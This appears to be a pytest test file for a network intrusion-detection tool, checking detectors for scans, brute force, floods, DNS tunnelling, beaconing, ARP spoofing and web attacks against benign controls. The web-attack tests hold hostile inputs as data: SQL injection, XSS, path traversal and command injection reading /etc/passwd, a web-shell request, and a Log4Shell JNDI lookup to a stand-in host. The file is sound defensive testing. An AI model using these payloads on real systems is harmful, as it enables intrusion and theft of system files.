"""Every detector: a positive fixture, the expected MITRE ID and severity logic, and a benign control."""
from conftest import by_name, feed, names
import fixtures as X
from app import frames as F


def test_vertical_port_scan(hub):
    feed(hub, X.port_scan())
    a = by_name(hub, "SYN port scan")
    assert len(a) == 1 and a[0]["mitre"] == "T1046" and a[0]["severity"] in ("high", "crit")


def test_port_scan_is_one_incident_not_thousands(hub):
    feed(hub, X.port_scan(n=5000))
    assert len(by_name(hub, "port scan")) == 1 and by_name(hub, "port scan")[0]["count"] >= 30


def test_null_fin_xmas_scans(hub):
    feed(hub, X.port_scan(flags="", src="1.1.1.1"))
    feed(hub, X.port_scan(flags="F", src="2.2.2.2"))
    assert {"NULL port scan", "FIN port scan"} <= names(hub)


def test_host_sweep(hub):
    feed(hub, X.host_sweep())
    assert by_name(hub, "host sweep")[0]["mitre"] == "T1046"


def test_ssh_brute_force(hub):
    feed(hub, X.brute(22))
    a = by_name(hub, "SSH brute force")
    assert a and a[0]["mitre"] == "T1110" and a[0]["severity"] == "crit"   # 10.0.0.5 is a critical asset


def test_other_services_brute_force(hub):
    feed(hub, X.brute(3389, src="9.9.9.9", dst="10.0.0.12"))
    feed(hub, X.brute(21, src="8.8.1.1", dst="10.0.0.12"))
    assert {"RDP brute force", "FTP brute force"} <= names(hub)


def test_smb_needs_more_attempts_than_ssh(hub):
    feed(hub, X.brute(445, n=15, src="10.0.0.9", dst="10.0.0.31"))
    assert not by_name(hub, "SMB brute force")


def test_syn_flood(hub):
    feed(hub, X.syn_flood())
    a = by_name(hub, "SYN flood")
    assert a and a[0]["mitre"] == "T1498" and a[0]["severity"] == "crit"
    assert not by_name(hub, "port scan")                           # many sources + one port is a flood, not a scan


def test_udp_icmp_floods_land_amplification(hub):
    feed(hub, X.udp_flood()); feed(hub, X.icmp_flood()); feed(hub, X.land()); feed(hub, X.dns_amp())
    assert {"UDP flood", "ICMP flood", "DNS amplification"} <= names(hub)
    assert any(n.startswith("Land attack") for n in names(hub))
    assert by_name(hub, "amplification")[0]["mitre"] == "T1498.002"


def test_dns_tunnelling(hub):
    feed(hub, X.dns_tunnel())
    a = by_name(hub, "tunnelling")
    assert a and a[0]["mitre"] == "T1071.004"
    assert by_name(hub, "TXT")                                     # TXT volume detector too


def test_normal_dns_is_quiet(hub):
    feed(hub, X.normal_dns())
    assert not hub.alerts


def test_beaconing(hub):
    feed(hub, X.beacon())
    a = by_name(hub, "Beaconing")
    assert a and a[0]["mitre"] == "T1071" and abs(a[0]["evidence"]["mean_interval_s"] - 10) < 0.5
    assert len(a) == 1                                              # one incident: the name no longer embeds changing statistics


def test_human_browsing_is_not_beaconing(hub):
    feed(hub, X.human_browsing())
    assert not by_name(hub, "Beaconing")


def test_exfiltration(hub):
    feed(hub, X.bulk_out(25))
    a = by_name(hub, "outbound transfer")
    assert a and a[0]["mitre"] == "T1048"


def test_small_upload_is_quiet(hub):
    feed(hub, X.bulk_out(5))
    assert not by_name(hub, "outbound transfer")


def test_arp_spoofing(hub):
    feed(hub, X.arp_spoof())
    a = by_name(hub, "ARP spoofing")
    assert a and a[0]["mitre"] == "T1557.002" and a[0]["evidence"]["new_mac"] == "02:de:ad:be:ef:01"


def test_cleartext_credentials_and_no_secret_in_alert(hub):
    feed(hub, X.ftp_login())
    a = by_name(hub, "Cleartext credentials (FTP)")
    assert a and a[0]["mitre"] == "T1040"
    assert "hunter2" not in str(a[0])


def test_web_attacks(hub):
    cases = {"SQL injection": "/i.php?id=1' UNION SELECT NULL--", "Cross-site scripting": "/s?q=<script>alert(1)</script>",
             "Path traversal": "/d?f=../../../etc/passwd", "Command injection": "/p?h=1;cat /etc/passwd",
             "Log4Shell": "/?x=${jndi:ldap://e.example/a}", "Web shell": "/up/c99.php?cmd=id"}
    for i, (name, uri) in enumerate(cases.items()):
        feed(hub, X.web(uri, t=X.T0 + i))
    for n in cases:
        assert by_name(hub, n), n
    assert by_name(hub, "Log4Shell")[0]["severity"] == "crit"


def test_encoded_sqli_and_scanner_ua(hub):
    feed(hub, X.web("/i.php?id=1%27%20OR%201%3D1--", ua="sqlmap/1.7.2"))
    assert by_name(hub, "SQL injection") and by_name(hub, "scanner user-agent")


def test_clean_web_traffic_is_quiet(hub):
    feed(hub, X.web("/products?page=2"))
    assert not hub.alerts


def test_weak_tls(hub):
    feed(hub, X.tls_old())
    assert by_name(hub, "TLS 1.0")
    hub2_alerts = len(hub.alerts)
    feed(hub, X.tls_modern())
    assert len(hub.alerts) == hub2_alerts


def test_threat_intel_ip_and_domain(hub):
    hub.intel.add("91.214.124.7", "feodo"); hub.intel.add("evil-feed.example", "custom")
    feed(hub, [(X.T0, F.tcp("10.0.0.23", "91.214.124.7", 5000, 443, "S")), (X.T0 + 1, F.dns_query("10.0.0.14", "10.0.0.1", "c2.evil-feed.example"))])
    assert by_name(hub, "blocklisted IP") and by_name(hub, "Blocklisted domain")
    assert by_name(hub, "blocklisted IP")[0]["evidence"]["feed"] == "feodo"


def test_benign_background_traffic_raises_no_alerts(hub):
    feed(hub, X.normal_mix(60))
    assert hub.total_packets > 3000 and not hub.alerts, names(hub)


def test_suppress_rule_and_disable_detector(hub):
    hub.s.suppress = [{"detector": "Port scan", "src": "185.220.101.4"}]
    feed(hub, X.port_scan())
    assert not by_name(hub, "port scan")
    hub.s.suppress = []; hub.s.disabled_detectors = ["Brute force"]
    feed(hub, X.brute(22))
    assert not by_name(hub, "brute force")


def test_thresholds_are_configurable(hub):
    hub.s.thresholds["scan_ports"] = 500
    feed(hub, X.port_scan(n=200))
    assert not by_name(hub, "port scan")


def test_incident_dedupe_and_resolved_reopens(hub):
    feed(hub, X.port_scan(n=100))
    a = by_name(hub, "port scan")[0]
    hub.update_alert(a["id"], "tester", status="Resolved")
    feed(hub, X.port_scan(n=100, t=X.T0 + 30))
    assert len(by_name(hub, "port scan")) == 2                     # a resolved incident does not swallow new activity
